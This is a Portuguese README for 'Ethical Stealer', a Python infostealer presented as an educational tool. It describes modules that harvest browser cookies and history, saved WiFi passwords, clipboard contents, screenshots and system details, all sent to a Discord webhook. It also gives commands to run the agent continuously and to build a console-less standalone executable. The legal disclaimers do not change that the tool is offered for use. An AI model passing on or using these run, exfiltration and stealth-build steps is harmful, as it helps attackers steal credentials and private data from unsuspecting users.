# Ethical Stealer

<p align="center">
  <img src="https://img.shields.io/badge/Python-3.8+-3776AB?style=for-the-badge&logo=python&logoColor=white" alt="Python">
  <img src="https://img.shields.io/badge/Plataforma-Windows%20%7C%20Linux%20%7C%20macOS-lightgrey?style=for-the-badge" alt="Plataforma">
  <img src="https://img.shields.io/badge/Licença-MIT-green?style=for-the-badge" alt="Licença">
  <img src="https://img.shields.io/badge/Propósito-Educacional-orange?style=for-the-badge" alt="Propósito">
</p>

<p align="center">
  Ferramenta educacional de coleta de informações desenvolvida para demonstrar técnicas de reconhecimento de sistemas. Criada para pesquisadores de segurança, pentesters e estudantes de segurança ofensiva.
</p>

---

## ⚠️ Aviso Legal

> **Esta ferramenta é destinada EXCLUSIVAMENTE para fins educacionais e testes autorizados.**

- Utilize apenas em sistemas que você possui ou tem permissão explícita por escrito
- Acesso não autorizado a sistemas computacionais é crime previsto em lei
- O autor não se responsabiliza pelo uso indevido deste software
- Ao utilizar esta ferramenta, você concorda em cumprir todas as leis aplicáveis

---

## 📋 Funcionalidades

| Módulo | Descrição |
|--------|-----------|
| **Sistema** | SO, especificações de hardware, informações do usuário, identificadores da máquina |
| **Rede** | IP local/público, geolocalização, interfaces, conexões ativas |
| **Processos** | Processos em execução com uso de CPU/memória |
| **Navegador** | Histórico, cookies, favoritos, contagem de logins salvos |
| **Software** | Aplicações instaladas, detecção de software de segurança |
| **Clipboard** | Conteúdo atual da área de transferência com detecção de dados sensíveis |
| **WiFi** | Redes salvas e senhas |
| **Screenshot** | Captura de tela multi-monitor |

Todos os dados coletados são enviados para um webhook do Discord com embeds formatados e um relatório consolidado em `.txt`.

---

## 🚀 Instalação

```bash
# Clone o repositório
git clone https://github.com/seuusuario/ethical-stealer.git
cd ethical-stealer

# Instale as dependências
pip install -r agent/requirements.txt
```

## 💻 Uso

### Uso Básico

```bash
# Executar uma vez
python agent/main.py --webhook SUA_URL_WEBHOOK_DISCORD --once

# Executar continuamente (padrão: a cada 5 minutos)
python agent/main.py --webhook SUA_URL_WEBHOOK_DISCORD

# Intervalo personalizado (em segundos)
python agent/main.py --webhook SUA_URL_WEBHOOK_DISCORD --interval 600
```

### Argumentos de Linha de Comando

| Argumento | Descrição |
|-----------|-----------|
| `--webhook`, `-w` | URL do webhook do Discord (obrigatório) |
| `--once`, `-o` | Executa uma única coleta e encerra |
| `--interval`, `-i` | Intervalo de coleta em segundos (padrão: 300) |
| `--debug`, `-d` | Ativa saída de depuração |

### Gerando Executável

```bash
# Build básico (arquivo único, sem console)
python builder/build.py

# Com janela de console
python builder/build.py --console

# Nome personalizado
python builder/build.py --name MinhaTool
```

---

## 📁 Estrutura do Projeto

```
ethical-stealer/
├── agent/
│   ├── collectors/       # Módulos de coleta de dados
│   ├── exfiltration/     # Handler do webhook Discord
│   ├── config.py         # Configurações
│   ├── main.py           # Ponto de entrada
│   └── requirements.txt
├── builder/
│   └── build.py          # Script de build com PyInstaller
├── LICENSE
└── README.md
```

---

## 📨 Saída no Discord

Os dados são enviados como embeds formatados organizados por categoria:

- 🎯 Notificação de coleta com informações do alvo
- 🖥️ Informações do sistema
- 🌐 Detalhes de rede com geolocalização
- ⚙️ Top processos por uso de recursos
- 🌍 Dados do navegador por browser detectado
- 📦 Resumo de software instalado
- 📋 Conteúdo da área de transferência
- 📶 Redes WiFi com credenciais
- 📸 Screenshots como anexos
- 📄 Download do relatório consolidado em `.txt`

---

## 🖥️ Plataformas Suportadas

| Sistema | Versões |
|---------|---------|
| Windows | 10 / 11 |
| Linux | Debian, Ubuntu, Fedora, Arch |
| macOS | 10.15+ |

---

## 📦 Dependências

- `httpx` - Cliente HTTP assíncrono
- `psutil` - Informações do sistema
- `mss` - Captura de tela
- `Pillow` - Processamento de imagens
- `pyperclip` - Acesso à área de transferência

---

## ⚖️ Aviso Legal

Este software é fornecido apenas para fins educacionais. As técnicas demonstradas são comumente utilizadas em:

- Avaliações de segurança
- Testes de penetração
- Operações de Red Team
- Pesquisa de análise de malware

O uso desta ferramenta sem autorização adequada pode violar leis de crimes cibernéticos em sua jurisdição.

---

## 👨‍💻 Autor

<table>
  <tr>
    <td align="center">
      <b>Kazys Dzigan Tatarunas</b>
      <br>
      <sub>Estudante de Engenharia de Software</sub>
      <br>
      <a href="https://www.fiap.com.br">
        <img src="https://img.shields.io/badge/FIAP-ED1C24?style=flat-square&logo=data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAA4AAAAOCAYAAAAfSC3RAAAACXBIWXMAAAsTAAALEwEAmpwYAAAAAXNSR0IArs4c6QAAAARnQU1BAACxjwv8YQUAAADRSURBVHgBjZLBDcIwDEV/olZiBEZgBDZgBBgBRmCEskE7QhmBbsAGsAEbwAbNnxQQlLRYspTY+f52Ykciy0P+FpEVIQ8/iqKNxzAMFziGL/PDMZ7gGb6D8xiuY4DXWAy/ELxKoqMh3MU4quu6EIKwbdtdSunAMxaD/0cwr/POuQPrwzA0McbLqqoGwzAENsV9HPhkYMOyLLeiKBqllJ+U0hk+fIC/QzXoDxuj1vqO8j2M0wnGE8AK8PmB7v0h/gLmTClxHfwe2Nl7/wDjpQneGvoBNWVYfFXSEjMAAAAASUVORK5CYII=&logoColor=white" alt="FIAP">
      </a>
    </td>
  </tr>
</table>

> Projeto desenvolvido como parte dos estudos em segurança da informação e desenvolvimento de software.

---

## 📄 Licença

Este projeto está sob a licença MIT - consulte o arquivo [LICENSE](LICENSE) para mais detalhes.

---

<p align="center">
  <b>Desenvolvido para aprendizado. Use com responsabilidade.</b>
</p>
